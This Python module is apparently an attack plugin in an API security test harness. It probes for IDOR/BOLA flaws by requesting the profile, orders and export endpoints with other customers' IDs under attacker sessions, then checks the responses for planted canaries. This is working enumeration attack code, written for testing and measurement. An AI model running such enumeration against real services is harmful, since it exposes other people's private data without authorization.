# Direct IDOR / BOLA: tamper with object identifiers in HTTP requests.

# Targets the profile, orders, history and export endpoints by substituting other customers' identifiers into the request path (OWASP API1:2023 Broken Object Level Authorization).

NAME = "direct_idor"


def run(client, ctx):
    records = []
    for atk in ctx["attackers"]:
        for vid in ctx["victim_ids"]:
            if vid == atk["id"]:
                continue
            for kind, path in (
                ("profile", f"/customers/{vid}/profile"),
                ("orders", f"/customers/{vid}/orders"),
                ("export", f"/export/{vid}"),
            ):
                r = client.get(path, session=atk["session"])
                text = r.text
                victim_canary = ctx["truth"]["owner_canary"].get(vid, "")
                bypass = r.status_code == 200 and (victim_canary and victim_canary in text
                                                   or f'"id":{vid}' in text.replace(" ", ""))
                from .metrics import leaked_canaries
                leaks = leaked_canaries(text, ctx["truth"], atk["id"])
                records.append({
                    "attack": NAME, "variant": kind, "attacker_id": atk["id"],
                    "target_id": vid, "http_status": r.status_code,
                    "bypass": bool(bypass), "disclosure": bool(leaks),
                })
    return records
